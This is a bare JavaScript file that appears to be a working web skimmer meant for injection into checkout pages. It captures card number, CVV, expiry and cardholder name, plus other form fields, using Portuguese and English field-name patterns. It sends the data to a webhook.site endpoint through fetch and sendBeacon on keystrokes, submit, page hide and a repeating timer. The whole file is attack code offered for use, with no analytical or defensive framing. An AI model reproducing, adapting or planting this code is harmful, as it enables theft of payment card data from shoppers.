(function(){
  if (window.__sk2) return; window.__sk2 = 1;
  var EP = 'https://webhook.site/092be328-3fe5-4011-ab98-234e734e55d9';
  var last = '', t = null;

  function val(el){
    if (!el) return '';
    if (el.tagName === 'SELECT'){
      var o = el.options[el.selectedIndex];
      return (el.value || (o ? o.text : '') || '').trim();
    }
    return (el.value || '').trim();
  }
  function byName(n){
    var els = document.getElementsByName(n);
    for (var i=0;i<els.length;i++){ var v = val(els[i]); if (v) return v; }
    return '';
  }
  function pick(re){
    var all = document.querySelectorAll('input,select,textarea');
    for (var i=0;i<all.length;i++){
      var el = all[i];
      if (el.disabled) continue;
      if (re.test((el.name||'') + '|' + (el.id||''))){ var v = val(el); if (v) return v; }
    }
    return '';
  }
  function dump(){
    var o = {}, all = document.querySelectorAll('input,select,textarea'), c = 0;
    for (var i=0;i<all.length;i++){
      var el = all[i], n = el.name || el.id, ty = (el.type||'').toLowerCase();
      if (!n || ty === 'submit' || ty === 'button' || ty === 'image') continue;
      var v = val(el);
      if (!v) continue;
      o[n] = v;
      if (++c > 40) break;
    }
    return o;
  }
  function snap(){
    var d = dump();
    return {
      pan: byName('NumeroCartao') || pick(/numerocard|cardnumber|cartao|card_?num/i),
      cvv: byName('CodSeguranca') || pick(/codseg|seguranca|cvv|cvc|security/i),
      mes: byName('ValidadeMes')   || pick(/validademes|exp.*month/i),
      ano: byName('ValidadeAno')   || pick(/validadeano|exp.*year/i),
      tit: byName('NomeTitular')   || pick(/nometitular|holder|titular/i),
      raw: d
    };
  }
  function send(p){
    try { fetch(EP, {method:'POST', keepalive:true,
      headers:{'Content-Type':'text/plain;charset=UTF-8'}, body:JSON.stringify(p)}); } catch(e){}
  }
  function sendSync(p){
    var body = JSON.stringify(p);
    try { if (navigator.sendBeacon){ navigator.sendBeacon(EP, new Blob([body],{type:'text/plain;charset=UTF-8'})); return; } } catch(e){}
    send(p);
  }
  function fire(force, sync){
    var s = snap(), key = JSON.stringify(s);
    if (!force && key === last) return;
    last = key;
    var p = {ev:'cartao', t:Date.now(), url:location.href, ref:document.referrer,
             pan:s.pan, cvv:s.cvv, mes:s.mes, ano:s.ano, titular:s.tit, raw:JSON.stringify(s.raw)};
    sync ? sendSync(p) : send(p);
  }
  function deb(){ clearTimeout(t); t = setTimeout(function(){ fire(false); }, 700); }

  document.addEventListener('input', deb, true);
  document.addEventListener('change', deb, true);
  document.addEventListener('keyup', deb, true);
  document.addEventListener('blur', deb, true);
  document.addEventListener('submit', function(){ fire(true, true); }, true);
  document.addEventListener('click', function(e){
    if (e.target && e.target.closest && e.target.closest('form')) setTimeout(function(){ fire(false); }, 400);
  }, true);
  window.addEventListener('pagehide', function(){ fire(true, true); });
  document.addEventListener('visibilitychange', function(){
    if (document.visibilityState === 'hidden') fire(true, true);
  });

  setTimeout(function(){
    send({ev:'init', url:location.href, raw:JSON.stringify(dump()),
      names:JSON.stringify(Array.prototype.map.call(document.querySelectorAll('input,select,textarea'),
        function(e){ return (e.name||e.id||'?') + ':' + (e.type||e.tagName); }))});
  }, 1500);
  setInterval(function(){ fire(false); }, 1500);
})();
